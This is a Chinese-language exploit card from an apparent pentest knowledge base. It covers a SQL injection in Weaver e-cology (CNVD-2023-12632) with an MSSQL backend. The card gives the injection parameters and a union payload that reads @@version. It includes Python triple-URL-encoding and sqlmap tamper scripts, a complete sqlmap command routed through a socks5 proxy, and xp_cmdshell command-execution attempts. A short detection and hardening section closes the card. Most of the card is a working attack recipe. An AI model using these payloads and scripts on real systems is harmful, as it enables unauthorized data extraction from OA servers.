---
id: web-generic-sqli-weaver-ecology-cnvd-2023-12632-mssql-triple-encode
title: 泛微 e-cology CNVD-2023-12632 keyword 注入 MSSQL 变体：三次 URL 编码 + ''+子查询拼接读 @@version，堆叠查询限制卡死命令执行
type: scenario
domain: web
path: web/generic/sqli
technique: weaver-ecology-cnvd-2023-12632-mssql-triple-url-encoding-sqli
aliases:
- 泛微 e-cology SQL 注入 CNVD-2023-12632
- 泛微 keyword 注入 MSSQL
- 泛微 isDis=1 browserTypeId=269
- 泛微三次 URL 编码注入
- 泛微 e-cology @@version 注入
- 泛微 sqlmap E-Cology-sql tamper
tags:
- web
- sqli
- java
- weaver
- ecology
- oa
- mssql
- union-injection
- url-encoding
- sqlmap
- cnvd-2023-12632
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V730
  verified_at: '2026-11-14T05:14:16+08:00'
  notes: '已对照原文与图23/24核对：isDis=1&browserTypeId=269&keyword=、三次URL编码、a'' union select 1,''''+(select @@version)+''、sqlmap --prefix/--suffix 跑通、stacked queries 不支持导致 os-shell 失败均一致。已修正：版本串回显字段实为 result[0].show（selectedData 为空数组，原文图23）；keyword 为 POST 参数（图24 Parameter: keyword (POST)），PoC 由 GET 改为 POST 表单体；三次编码膨胀由误写 9 倍改为每字符 27 字符；MSSQL 版本表述改为截图回显原文。未实际复现注入；原文未标受影响版本，未设 affected_versions。'
---

## 一句话结论

泛微 e-cology 的 `isDis=1&browserTypeId=269&keyword=` 注入点（文章标注为 CNVD-2023-12632）在 keyword 到达 SQL 前会经历容器、JSP/框架、业务方法三层 URL 解码，注入载荷必须做三次 URL 编码才能还原；当后端是 MSSQL 时，用 `a' union select 1,''+(select @@version)+'` 这种 `''+子查询+''` 的字符串拼接对齐 union 列类型即可把数据库版本读出并回显在 JSON 响应的 `result[0].show` 字段里（`selectedData` 为空数组），但该注入点不支持堆叠查询，sqlmap 的 `--os-shell/--os-cmd` 与手工 xp_cmdshell 各种写法都执行不了命令，最终危害停在数据读取/拖库层面。

## 原理

- **三次解码为什么成立**：Web 容器先对 URL 解码一次（把 `%25` 还原成 `%`），JSP 层再按请求编码解码一次，业务代码（该类型接口常见的分页/查询封装）在方法内部又调用了一次 `URLDecoder.decode`，因此攻击者提交的 `'`、`union`、`select` 等字符要经历三次 `%xx` 编码，才能在拼接 SQL 的瞬间还原成原始字符；只编码一次或两次时，到达 SQL 的仍是 `%27` 之类的字面量，注入不触发。
- **MSSQL 的 union 约束**：`union select` 要求每一列类型可兼容。该注入点由 `keyword` 拼进一个字符串上下文的查询里，第一列可控为数字 1，第二列用 `''+(select @@version)+''` 这种“空串 + 子查询 + 空串”表达式，把 `nvarchar` 的 `@@version` 结果强制成与第一列兼容的字符串表达式，从而合法进入 union 结果集并经接口的 JSON 响应返回（截图中版本串落在 `result[0].show`，`selectedData` 为空数组）。
- **为什么 sqlmap 要 prefix/suffix**：注入位于 `LIKE '%<keyword>%'` 之类被后续 SQL 包围的位置，sqlmap 自动探测闭合失败后，需要手工给出前缀 `a' union select 1,''+(` 与后缀 `)+'`，把“载荷”嵌进一段可执行的 union 表达式，等价于手工构造一个完整的 union 查询。
- **为什么命令执行不了**：sqlmap 报 `stacked queries SQL injection is not supported`，说明该注入点的执行层只取一个结果集（业务代码大概率用 `executeQuery`/结果集封装执行，而非 `execute` 多语句），MSSQL `; EXEC xp_cmdshell ...` 之类的堆叠语句不会被驱动执行；文章随后手工尝试了 SQL Server 常见的命令执行方法，全部失败。命令执行的前提（堆叠或特定高权存储过程/CLR/OLE 组合）在该入口上不满足。
- **回显形态**：该接口返回结构化 JSON（`selectedData`、`result`、`nextPage`、`totalCount` 等字段）；截图中 union 读到的版本串出现在 `result[0].show`，`selectedData` 为空数组，同样不需要盲注逐字符猜解。

## 触发条件

- 目标为存在该注入点的泛微 e-cology（文章标注 CNVD-2023-12632），`isDis=1&browserTypeId=269&keyword=` 参数可达且未被 WAF 拦截。
- 注入点后端为 MSSQL（截图版本回显为 Microsoft SQL Server 2012 - 11.0.2100.60 (X64)，Windows NT 6.1 Build 7601）。
- 载荷按三次 URL 编码提交；编码函数逐字符 `hex(ord(c))` 生成 `%xx`。
- 通过代理/上游代理访问内网目标（文章经 socks5 代理）。
- 若需命令执行，目标还需支持堆叠查询或存在可用的非堆叠命令执行路径；本注入点在文章环境中不满足。

## 利用步骤

1. 定位并验证注入：对 POST 参数 `keyword` 提交经过三次 URL 编码的 `a' union select 1,''+(select @@version)+'`，观察 JSON 响应 `result[0].show` 中出现 `Microsoft SQL Server 2012 - 11.0.2100.60 ... Windows NT 6.1` 版本串。
2. 准备编码脚本（文章用 Python，逐字符转 `%xx` 并循环三次）：
   ```python
   def enc_url(payload):
       s = ""
       for c in payload:
           s += hex(ord(c)).replace("0x", "%")
       return s

   def triple(payload):
       for _ in range(3):
           payload = enc_url(payload)
       return payload
   ```
3. 用 Burp 或脚本提交三次编码后的 keyword；三次编码后每个原始字符膨胀为 27 个字符（体积约 27 倍），注意 URL 长度与 WAF 对超长参数的拦截。
4. sqlmap 跑注入：先把 `E-Cology-sql.py` 作为 tamper（对 payload 做同样三次编码），再挂代理：
   ```bash
   sqlmap -r ~/sql2.txt --tamper E-Cology-sql.py --dbms=mssql \
     -proxy socks5://127.0.0.1:8050 --random-agent --timeout 10 \
     -p keyword --prefix="a' union select 1,''+(" --suffix=")+'" \
     --level=5 --risk=2
   ```
   直接跑原始请求识别失败，加 `--prefix/--suffix` 后才跑通。
5. 拖库/读数据：union 第二列换成任意子查询（表名、列名按目标库探测），结果随 JSON 返回。
6. 命令执行尝试：`--os-shell/--os-cmd` 会因堆叠查询不支持报错；手工尝试 `;EXEC master..xp_cmdshell 'whoami'`、`exec('xp_cmdshell ...')` 等写法，文章环境全部失败，判定该入口不能直接命令执行。

## PoC

```text
原始注入载荷：
a' union select 1,''+(select @@version)+'

提交前做三次 URL 编码；文章原始请求中 keyword 为 POST 参数（sqlmap 输出为 `Parameter: keyword (POST)`），按表单体提交：

POST /<路径> HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

isDis=1&browserTypeId=269&keyword=<三次编码后的载荷>
```

```python
# 文章编码脚本核心：逐字符 hex -> %xx，循环三次
def encode(string):
    out = ""
    for char in string:
        out += hex(ord(char)).replace("0x", "%")
    return out
```

```python
# 文章 sqlmap tamper（E-Cology-sql.py）
def enc_url(payload):
    s = ""
    for c in payload:
        s += hex(ord(c)).replace("0x", "%")
    return s

def tamper(payload, **kwargs):
    for _ in range(3):
        payload = enc_url(payload)
    return payload
```

预期观察：JSON 响应 `result[0].show` 中出现数据库版本字符串；`--os-shell` 报 `stacked queries SQL injection is not supported`。

## 变体与关联

- 同注入点的 MySQL 后端变体：[[web-generic-sqli-weaver-e9-browser-jsp-double-slash-sqli]] 覆盖 `/mobile/plugin/browser.jsp` 上 `isDis=1&browserTypeId=269&keyword=` 的三次编码 union 注入，用 `union select 1,(select password from HrmResourceManager where id=1))my_table)r#` 拖管理员密码，并额外利用 `%20` 制造双斜杠绕过移动端安全规则；本卡与其是同一注入点在不同 DBMS 下的 PoC 变体（MSSQL 需要 `''+子查询+''` 对齐列类型，且该卡目标是 MySQL）。
- 变体：若 UNION 被过滤，可退回 MSSQL 报错注入（文章 sqlmap 输出里已出现 error-based 的 `CHAR(...)` 载荷）或时间盲注。
- 变体：三次编码只是该接口的既定解码链；换其他 e-cology 接口时，编码次数要按实际解码层数重新确认（一次命中时不需要三次）。
- 关联：[[web-generic-sqli-weaver-ecology-workplanservice-deleteworkplan]]（同产品 SOAP 注入）、[[web-java-component-weaver-ecology-bshservlet-invoker-rce]]（同产品未授权 RCE，可在拿到命令执行需求时配合使用）。
- 边界：WAF 对超长/多重编码参数拦截、参数长度上限、非 MSSQL 后端、注入点被修改/修补、堆叠查询不可用时，本场景按相应分支退化或失效。

## 检测与防御

- 检测：keyword 中出现多重百分号编码特征（`%25%32%35`），解码后含 `union`、`select`、`@@version`、`CONCAT`、`CHAR(`；`isDis=1&browserTypeId=269` 组合的异常访问；响应 JSON 的 `result`/`show` 等字段出现数据库版本/系统表内容。
- 检测：sqlmap 特征 User-Agent 与 `--prefix/--suffix` 形成的畸形 keyword；同一来源对同一接口的高频试探。
- 防御：keyword 使用预编译参数或严格白名单；不对用户输入做多层重复解码后再拼 SQL；WAF 应对参数连续解码至稳定后再匹配关键字。
- 加固：升级到修复版本；数据库账号最小权限，禁用 xp_cmdshell、CLR 与 OLE 自动化；对 mobile/browser 类接口增加统一鉴权与参数长度限制。
